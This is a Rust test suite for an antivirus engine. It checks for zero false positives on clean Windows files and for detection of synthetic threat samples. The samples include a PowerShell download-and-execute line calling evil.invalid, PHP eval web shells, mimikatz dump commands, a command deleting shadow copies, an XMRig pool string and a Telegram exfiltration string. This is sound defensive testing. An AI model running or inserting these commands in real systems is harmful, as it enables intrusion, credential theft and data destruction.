//! Safe isolated Windows Sandbox Evaluation Suite:
//! Verifies 0% false positives on real OS/app binaries & clean synthetic documents,
//! and 100% detection across static, archive, polyglot, document, XOR, behavioral,
//! Real-Time Shield, and Ransomware Canary scenarios — all inside an isolated target/uv_sandbox_* directory without executing malware.

use engine_core::ai_engine::ThreatVerdict;
use engine_core::{process_guard, quarantine, ransomware, scanner, AntivirusEngine};
use std::fs;
use std::io::Write;
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};
use threat_db::ThreatDatabase;

struct SandboxDir(PathBuf);

impl SandboxDir {
    fn new(tag: &str) -> Self {
        let dir = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("..")
            .join("..")
            .join("target")
            .join(format!("uv_sandbox_{tag}_{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("create isolated sandbox dir");
        Self(dir)
    }

    fn path(&self) -> &Path {
        &self.0
    }
}

impl Drop for SandboxDir {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
    }
}

fn crc32(data: &[u8]) -> u32 {
    let mut crc = 0xFFFF_FFFFu32;
    for &b in data {
        crc ^= b as u32;
        for _ in 0..8 {
            let mask = (crc & 1).wrapping_neg();
            crc = (crc >> 1) ^ (0xEDB8_8320 & mask);
        }
    }
    !crc
}

fn build_stored_zip(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut out = Vec::new();
    let mut central = Vec::new();
    for (name, data) in entries {
        let offset = out.len() as u32;
        let csum = crc32(data);
        let nb = name.as_bytes();
        // Local File Header
        out.extend_from_slice(b"PK\x03\x04");
        out.extend_from_slice(&20u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes()); // store
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&csum.to_le_bytes());
        out.extend_from_slice(&(data.len() as u32).to_le_bytes());
        out.extend_from_slice(&(data.len() as u32).to_le_bytes());
        out.extend_from_slice(&(nb.len() as u16).to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(nb);
        out.extend_from_slice(data);

        // Central Directory Header
        central.extend_from_slice(b"PK\x01\x02");
        central.extend_from_slice(&20u16.to_le_bytes());
        central.extend_from_slice(&20u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&csum.to_le_bytes());
        central.extend_from_slice(&(data.len() as u32).to_le_bytes());
        central.extend_from_slice(&(data.len() as u32).to_le_bytes());
        central.extend_from_slice(&(nb.len() as u16).to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u32.to_le_bytes());
        central.extend_from_slice(&offset.to_le_bytes());
        central.extend_from_slice(nb);
    }
    let cd_offset = out.len() as u32;
    let cd_size = central.len() as u32;
    out.extend_from_slice(&central);
    out.extend_from_slice(b"PK\x05\x06");
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&(entries.len() as u16).to_le_bytes());
    out.extend_from_slice(&(entries.len() as u16).to_le_bytes());
    out.extend_from_slice(&cd_size.to_le_bytes());
    out.extend_from_slice(&cd_offset.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out
}

/// Build a synthetic PE32 binary with customizable section flags, imports, overlay, and writable/RWX flags.
fn build_synthetic_pe32(
    rwx_section: bool,
    installer_overlay: bool,
    resource_only_dll: bool,
    extra_code_strings: &[u8],
) -> Vec<u8> {
    let mut buf = vec![0u8; 0x200];
    buf[0] = b'M';
    buf[1] = b'Z';
    buf[0x3C..0x40].copy_from_slice(&0x80u32.to_le_bytes());
    buf[0x80..0x84].copy_from_slice(b"PE\0\0");
    buf[0x84..0x86].copy_from_slice(&0x014Cu16.to_le_bytes());
    buf[0x86..0x88].copy_from_slice(&1u16.to_le_bytes());
    buf[0x94..0x96].copy_from_slice(&0x00E0u16.to_le_bytes());
    let chars: u16 = if resource_only_dll { 0x2102 } else { 0x0102 };
    buf[0x96..0x98].copy_from_slice(&chars.to_le_bytes());
    buf[0x98..0x9A].copy_from_slice(&0x010Bu16.to_le_bytes());
    let entry: u32 = if resource_only_dll { 0 } else { 0x1000 };
    buf[0xA8..0xAC].copy_from_slice(&entry.to_le_bytes());
    buf[0xB4..0xB8].copy_from_slice(&0x0040_0000u32.to_le_bytes());
    buf[0xB8..0xBC].copy_from_slice(&0x1000u32.to_le_bytes());
    buf[0xBC..0xC0].copy_from_slice(&0x200u32.to_le_bytes());
    buf[0xD0..0xD4].copy_from_slice(&0x4000u32.to_le_bytes());
    buf[0xD4..0xD8].copy_from_slice(&0x200u32.to_le_bytes());
    buf[0xF4..0xF8].copy_from_slice(&16u32.to_le_bytes());

    let mut sec_payload = if resource_only_dll {
        (0..4096).map(|i| ((i * 197 + 43) & 0xFF) as u8).collect::<Vec<u8>>()
    } else {
        vec![0x90u8; 4096]
    };
    if !extra_code_strings.is_empty() && sec_payload.len() > extra_code_strings.len() + 64 {
        sec_payload[64..64 + extra_code_strings.len()].copy_from_slice(extra_code_strings);
    }

    let sec_name = if resource_only_dll {
        b".rsrc\0\0\0"
    } else {
        b".text\0\0\0"
    };
    buf[0x178..0x180].copy_from_slice(sec_name);
    let raw_size = sec_payload.len() as u32;
    buf[0x180..0x184].copy_from_slice(&raw_size.to_le_bytes());
    buf[0x184..0x188].copy_from_slice(&0x1000u32.to_le_bytes());
    buf[0x188..0x18C].copy_from_slice(&raw_size.to_le_bytes());
    buf[0x18C..0x190].copy_from_slice(&0x200u32.to_le_bytes());
    let sec_chars: u32 = if resource_only_dll {
        0x4000_0040
    } else if rwx_section {
        0xE000_0020 // CODE | EXECUTE | READ | WRITE
    } else {
        0x6000_0020
    };
    buf[0x19C..0x1A0].copy_from_slice(&sec_chars.to_le_bytes());
    buf.extend_from_slice(&sec_payload);

    if installer_overlay {
        buf.extend_from_slice(b"NullsoftInst____clean_installer_payload");
        buf.extend((0..140_000).map(|i| ((i * 179 + 11) & 0xFF) as u8));
    }
    buf
}

#[test]
fn test_sandbox_clean_corpus_zero_false_positives() {
    let sb = SandboxDir::new("clean");
    let engine = AntivirusEngine::new();
    let db = engine.db.read().unwrap();
    let yara = engine.yara.read().unwrap();

    // 1. Real system & installed third-party binaries on Windows (present on test host)
    let mut real_bins: Vec<PathBuf> = [
        r"C:\Windows\System32\cmd.exe",
        r"C:\Windows\System32\notepad.exe",
        r"C:\Windows\System32\WerFault.exe",
        r"C:\Windows\explorer.exe",
        r"C:\Program Files\7-Zip\7z.exe",
        r"C:\Program Files\Git\usr\bin\msys-2.0.dll",
    ]
    .iter()
    .map(PathBuf::from)
    .collect();
    if let Ok(local_app) = std::env::var("LOCALAPPDATA") {
        let base = PathBuf::from(local_app).join("Programs");
        real_bins.push(base.join(r"Python\Python312\Lib\site-packages\win32\win32process.pyd"));
    }
    for p in &real_bins {
        if p.exists() {
            let finding = scanner::scan_single_file(p, db.as_ref(), &yara, 128 * 1024 * 1024, false);
            assert!(
                finding.is_none(),
                "False positive on clean host file {}: {:?}",
                p.display(),
                finding
            );
        }
    }

    // 2. Synthetic clean files written inside isolated sandbox
    let clean_docs: Vec<(&str, Vec<u8>)> = vec![
        ("notes.txt", b"Clean lecture notes on OS scheduling and memory pages.".to_vec()),
        ("admin_health.ps1", b"Get-Process | Sort-Object CPU -Descending | Select-Object -First 10\r\nWrite-Output 'OK'\r\n".to_vec()),
        ("syllabus.pdf", b"%PDF-1.7\n1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n".to_vec()),
        ("essay.docx", build_stored_zip(&[
            ("[Content_Types].xml", b"<Types></Types>"),
            ("word/document.xml", b"<w:document><w:body><w:p><w:r><w:t>Hello clean world</w:t></w:r></w:p></w:body></w:document>"),
        ])),
        ("math_script.wl", b"BeginPackage[\"Calculus`\"]\nf[x_] := Integrate[Sin[x]^2, x]\nEndPackage[]\n".repeat(8)),
        ("photo.png", [&b"\x89PNG\r\n\x1a\n\x00\x00\x00\x0dIHDR"[..], &[0xAB; 64]].concat()),
        ("pic.jpg", [&b"\xFF\xD8\xFF\xE0\x00\x10JFIF"[..], &[0x55; 64]].concat()),
        ("clip.mp4", [&b"\x00\x00\x00\x18ftypmp42\x00\x00\x00\x00"[..], &[0x33; 64]].concat()),
        ("notepad.lnk", {
            let mut lnk = vec![0x4C, 0x00, 0x00, 0x00, 0x01, 0x14, 0x02, 0x00];
            lnk.resize(20, 0);
            lnk.extend_from_slice(b"C:\\Windows\\System32\\notepad.exe");
            lnk
        }),
        ("AppSetup.exe", build_synthetic_pe32(false, true, false, b"")),
        ("mui_res.dll", build_synthetic_pe32(false, false, true, b"")),
    ];

    for (name, bytes) in clean_docs {
        let fp = sb.path().join(name);
        fs::write(&fp, &bytes).unwrap();
        let finding = scanner::scan_single_file(&fp, db.as_ref(), &yara, 128 * 1024 * 1024, false);
        assert!(
            finding.is_none(),
            "False positive on clean sandbox artifact {name}: {:?}",
            finding
        );
    }

    // 3. Real benign OS process run & check
    #[cfg(windows)]
    {
        use std::os::windows::process::CommandExt;
        let out = std::process::Command::new("cmd")
            .args(["/C", "echo", "sandbox_clean_ok"])
            .creation_flags(0x0800_0000)
            .output()
            .expect("benign cmd execution");
        assert!(out.status.success());

        let procs = process_guard::list_processes_with_risk();
        assert!(!procs.is_empty());
        for pr in &procs {
            if pr.name.eq_ignore_ascii_case("explorer.exe")
                || pr.name.eq_ignore_ascii_case("svchost.exe")
            {
                assert!(
                    pr.risk_score < 50.0,
                    "Unexpected high score on OS process {}: {} ({:?})",
                    pr.name,
                    pr.risk_score,
                    pr.risk_reasons
                );
            }
        }
    }

    // 4. Clean domain checks
    for safe in [
        "https://github.com/Mist-582",
        "https://windowsupdate.microsoft.com/check",
        "https://www.google.com/",
    ] {
        assert!(!db.check_url(safe).is_malicious, "Safe URL flagged: {safe}");
    }
}

#[test]
fn test_sandbox_malware_corpus_100_percent_detection() {
    let sb = SandboxDir::new("malware");
    let engine = AntivirusEngine::new();
    let db = engine.db.read().unwrap();
    let yara = engine.yara.read().unwrap();

    // Two clean decoys sitting alongside threats must stay clean
    let clean_txt = sb.path().join("clean_readme.txt");
    let clean_pdf = sb.path().join("clean_notes.pdf");
    fs::write(&clean_txt, b"Normal documentation inside sandbox.").unwrap();
    fs::write(&clean_pdf, b"%PDF-1.7\n1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n").unwrap();

    // Drop 19 diverse harmless synthetic threat artifacts (never executed!)
    let mut xor_stage: Vec<u8> = b"xxxx powershell hidden stage yyyy".iter().map(|b| b ^ 0x37).collect();
    xor_stage.extend(std::iter::repeat(0x37u8).take(64));

    let rels_follina = br#"<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject" Target="ms-msdt:/id PCWDiagnostic /skip force" TargetMode="External"/></Relationships>"#;
    let mut ole2_macro = Vec::from(&b"\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1"[..]);
    ole2_macro.extend_from_slice(b"____ _VBA_PROJECT AutoOpen WScript.Shell URLDownloadToFile ____");

    let mut gif_php_polyglot = Vec::from(&b"GIF89a\x01\x00\x01\x00\x00\x00\x00;"[..]);
    gif_php_polyglot.extend(vec![b'A'; 64]);
    gif_php_polyglot.extend_from_slice(b"<?php eval($_POST['cmd']); ?>");

    let mut bad_lnk = vec![0x4C, 0x00, 0x00, 0x00, 0x01, 0x14, 0x02, 0x00];
    bad_lnk.resize(20, 0);
    bad_lnk.extend_from_slice(b"C:\\Windows\\System32\\cmd.exe /c start E:\\_\\KWDJUpdate.exe");

    let injected_rwx_pe = build_synthetic_pe32(
        true,
        false,
        false,
        b"VirtualAllocEx\0WriteProcessMemory\0CreateRemoteThread\0NtUnmapViewOfSection\0",
    );

    let eicar_finding = scanner::scan_bytes(
        Path::new("01_eicar.com"),
        &scanner::eicar_test_bytes(),
        db.as_ref(),
        &yara,
        false,
    )
    .expect("EICAR in-memory check must detect threat");
    assert_eq!(eicar_finding.verdict, ThreatVerdict::Malicious);

    // PlugX / Korplug sideload pair in realistic hidden staging subfolder "_"
    let worm_sub = sb.path().join("_");
    fs::create_dir_all(&worm_sub).unwrap();
    let kw_exe = worm_sub.join("KWDJUpdate.exe");
    let kw_wl = worm_sub.join("KWDJUpdate.wl");
    fs::write(&kw_exe, b"MZ_KUWO_SIDELOAD_DECOY_TEST").unwrap();
    let wl_bytes: Vec<u8> = (0..1024).map(|i| ((i * 197 + 53) & 0xFF) as u8).collect();
    fs::write(&kw_wl, &wl_bytes).unwrap();
    for p in [&kw_exe, &kw_wl] {
        let f = scanner::scan_single_file(p, db.as_ref(), &yara, 128 * 1024 * 1024, false)
            .unwrap_or_else(|| panic!("Missed PlugX bundle artifact: {}", p.display()));
        assert_eq!(f.verdict, ThreatVerdict::Malicious);
    }

    let threats: Vec<(&str, Vec<u8>)> = vec![
        ("03_Documents.lnk", bad_lnk),
        ("04_autorun.inf", b"[Autorun]\r\nopen=usb_worm.exe\r\naction=Open folder to view files\r\n".to_vec()),
        ("05_dropper.ps1", b"powershell -ExecutionPolicy Bypass -EncodedCommand SQBFAFgA FromBase64String DownloadString('http://evil.invalid/x.ps1') Invoke-Expression".to_vec()),
        ("06_dropper.vbs", b"Set s = CreateObject(\"WScript.Shell\"): Set x = CreateObject(\"MSXML2.XMLHTTP\"): s.Run(\"calc.exe\")".to_vec()),
        ("07_miner.cfg", b"xmrig.exe --donate-level=1 --algo=randomx -o stratum+tcp://pool.invalid:4444".to_vec()),
        ("08_rat.bin", b"AsyncClient | AsyncRAT C2 stub".to_vec()),
        ("09_stealer.bin", b"stealing \\Telegram Desktop\\tdata -> https://api.telegram.org/bot123456/sendDocument".to_vec()),
        ("10_lsass_dump.bin", b"mimikatz sekurlsa::logonpasswords lsadump::sam".to_vec()),
        ("11_wipe_backups.bat", b"@echo off\r\nvssadmin delete shadows /all /quiet\r\nbcdedit /set {default} recoveryenabled no\r\n".to_vec()),
        ("12_shell.php", b"<?php eval(base64_decode($_POST['x'])); ?>".to_vec()),
        ("13_polyglot_avatar.gif", gif_php_polyglot),
        ("14_exploit.pdf", b"%PDF-1.7\n1 0 obj << /OpenAction 2 0 R >>\n2 0 obj << /S /JavaScript /JS (app.alert('x')) >>".to_vec()),
        ("15_follina.docx", build_stored_zip(&[("word/_rels/document.xml.rels", rels_follina)])),
        ("16_macro.doc", ole2_macro),
        ("17_xor_stage.bin", xor_stage),
        ("18_invoice.pdf.exe", b"MZ\x90\x00____double_ext_fake_invoice____".to_vec()),
        ("19_rwx_injector.exe", injected_rwx_pe),
    ];

    for (name, bytes) in &threats {
        let p = sb.path().join(name);
        fs::write(&p, bytes).unwrap();
    }

    for (name, _) in &threats {
        let p = sb.path().join(name);
        let finding = scanner::scan_single_file(&p, db.as_ref(), &yara, 128 * 1024 * 1024, false)
            .unwrap_or_else(|| panic!("Missed sandbox threat artifact: {name}"));
        assert_eq!(
            finding.verdict,
            ThreatVerdict::Malicious,
            "Expected Malicious verdict for {name}, got {:?}",
            finding
        );
    }

    // Synthetic ZIP sideloading bundle (in-memory ZIP container scan check)
    let zip_path = sb.path().join("20_plugx_bundle.zip");
    let zip_bytes = build_stored_zip(&[
        ("_/KWDJUpdate.exe", b"MZ_KUWO_SIDELOAD_DECOY_TEST"),
        ("_/KWDJUpdate.wl", &wl_bytes),
    ]);
    fs::write(&zip_path, zip_bytes).unwrap();
    let f = scanner::scan_single_file(&zip_path, db.as_ref(), &yara, 128 * 1024 * 1024, false)
        .expect("Must detect synthetic PlugX sideloading bundle inside ZIP");
    assert_eq!(f.verdict, ThreatVerdict::Malicious);

    // Clean decoys in the exact same directory remain unflagged
    assert!(scanner::scan_single_file(&clean_txt, db.as_ref(), &yara, 1024 * 1024, false).is_none());
    assert!(scanner::scan_single_file(&clean_pdf, db.as_ref(), &yara, 1024 * 1024, false).is_none());
}

#[test]
fn test_sandbox_live_realtime_shield_and_auto_quarantine() {
    let sb = SandboxDir::new("realtime");
    let rt_dir = sb.path().join("rt");
    fs::create_dir_all(&rt_dir).unwrap();

    let engine = AntivirusEngine::new();
    let hits: Arc<Mutex<Vec<String>>> = Arc::new(Mutex::new(Vec::new()));
    let hits_cb = Arc::clone(&hits);

    {
        let mut rt = engine.realtime.lock().unwrap();
        rt.set_watched_dirs(vec![rt_dir.clone()]);
        rt.set_auto_quarantine(true);
        rt.start(
            Arc::clone(&engine.db),
            Arc::clone(&engine.yara),
            Arc::clone(&engine.exclusions),
            Arc::clone(&engine.scan_cache),
            Arc::clone(&engine.yara_loaded_files),
            move |finding| {
                if let Ok(mut g) = hits_cb.lock() {
                    g.push(finding.file_name);
                }
            },
        );
    }

    // Give watcher a moment to arm ReadDirectoryChangesW
    std::thread::sleep(Duration::from_millis(300));

    // 1. Drop clean file -> must stay untouched
    let clean_path = rt_dir.join("student_report.txt");
    fs::write(&clean_path, b"Clean study notes written while Real-Time Shield is armed.").unwrap();

    // 2. Drop harmless synthetic YARA/AI threat payloads -> must be auto-quarantined live
    let miner_path = rt_dir.join("rt_miner.cfg");
    let ps1_path = rt_dir.join("rt_dropper.ps1");
    fs::write(
        &miner_path,
        b"xmrig.exe --donate-level=1 --algo=randomx -o stratum+tcp://pool.invalid:4444",
    )
    .unwrap();
    fs::write(
        &ps1_path,
        b"powershell -ExecutionPolicy Bypass -EncodedCommand SQBFAFgA FromBase64String DownloadString('http://evil.invalid/payload.ps1') Invoke-Expression",
    )
    .unwrap();

    let start = Instant::now();
    while start.elapsed() < Duration::from_secs(6) {
        if !miner_path.exists() && !ps1_path.exists() {
            let count = hits.lock().map(|g| g.len()).unwrap_or(0);
            if count >= 2 {
                break;
            }
        }
        std::thread::sleep(Duration::from_millis(120));
    }

    {
        let mut rt = engine.realtime.lock().unwrap();
        rt.stop();
    }

    assert!(clean_path.exists(), "Clean file must NOT be quarantined by Real-Time Shield");
    assert!(!miner_path.exists(), "XMRig miner config must be removed into quarantine by Real-Time Shield");
    assert!(!ps1_path.exists(), "PowerShell dropper must be removed into quarantine by Real-Time Shield");

    let recorded = hits.lock().unwrap().clone();
    assert!(recorded.iter().any(|n| n == "rt_miner.cfg"), "missed rt_miner.cfg callback: {recorded:?}");
    assert!(recorded.iter().any(|n| n == "rt_dropper.ps1"), "missed rt_dropper.ps1 callback: {recorded:?}");

    // Remove only our sandbox test entries from the quarantine vault
    let rt_prefix = rt_dir.to_string_lossy().to_ascii_lowercase();
    if let Ok(entries) = quarantine::list_quarantine() {
        for e in entries {
            if e.original_path.to_ascii_lowercase().starts_with(&rt_prefix) {
                let _ = quarantine::delete_entry(&e.id);
            }
        }
    }
}

#[test]
fn test_sandbox_live_ransomware_canary_detection() {
    let sb = SandboxDir::new("canary");
    let canary_dir = sb.path().join("canary");
    fs::create_dir_all(&canary_dir).unwrap();

    let mut rw = ransomware::RansomwareShield::new();
    let fired = Arc::new(Mutex::new(Vec::<String>::new()));
    let fired_cb = Arc::clone(&fired);

    rw.enable_in_dirs(&[canary_dir], move |alert| {
        if let Ok(mut g) = fired_cb.lock() {
            g.push(format!("{}:{}", alert.severity, alert.canary_path));
        }
    })
    .expect("arm canary inside isolated sandbox");

    let paths = rw.status().canary_paths;
    assert!(!paths.is_empty());

    // Simulate ransomware encrypting a canary document
    let victim = PathBuf::from(&paths[0]);
    let mut f = fs::OpenOptions::new().write(true).truncate(true).open(&victim).unwrap();
    f.write_all(b"ENCRYPTED_BY_RANSOMWARE_SIMULATION_XYZ").unwrap();
    drop(f);

    let start = Instant::now();
    while start.elapsed() < Duration::from_secs(4) {
        if !fired.lock().unwrap().is_empty() {
            break;
        }
        std::thread::sleep(Duration::from_millis(80));
    }

    rw.disable();
    let alerts = fired.lock().unwrap();
    assert!(!alerts.is_empty(), "Ransomware Canary must fire CRITICAL alert inside sandbox");
    assert!(alerts[0].starts_with("CRITICAL:"));
}

#[test]
fn test_sandbox_behavioral_process_and_network_guard() {
    let (s_exp, _) = process_guard::score_process_behavior(
        "explorer.exe",
        r"C:\Windows\explorer.exe",
        r"C:\Windows\explorer.exe",
    );
    assert_eq!(s_exp, 0.0);

    let (s_py, _) = process_guard::score_process_behavior(
        "python.exe",
        r"C:\Users\dev\AppData\Local\Programs\Python\Python312\python.exe",
        "python main.py",
    );
    assert_eq!(s_py, 0.0);

    let (s_ps, _) = process_guard::score_process_behavior(
        "powershell.exe",
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        "powershell -NoP -W Hidden -EncodedCommand aQBlAHgA DownloadString",
    );
    assert!(s_ps >= 58.0, "obfuscated powershell should score >= 58, got {s_ps}");

    let (s_vss, _) = process_guard::score_process_behavior(
        "cmd.exe",
        r"C:\Windows\System32\cmd.exe",
        "vssadmin delete shadows /all /quiet",
    );
    assert!(s_vss >= 85.0);

    let (s_plugx, _) = process_guard::score_process_behavior(
        "KWDJUpdate.exe",
        r"E:\_\KWDJUpdate.exe",
        r"E:\_\KWDJUpdate.exe",
    );
    assert!(s_plugx >= 90.0);

    let db = ThreatDatabase::with_builtin_signatures();
    assert!(db.check_url("https://malware.wicar.org/drop.exe").is_malicious);
    assert!(db.check_url("http://198.51.100.66:4444/stage").is_malicious);
    assert!(!db.check_url("https://github.com/Mist-582/Unfit-Venuzdonoa").is_malicious);
    assert!(!db.check_url("https://windowsupdate.microsoft.com/").is_malicious);
}
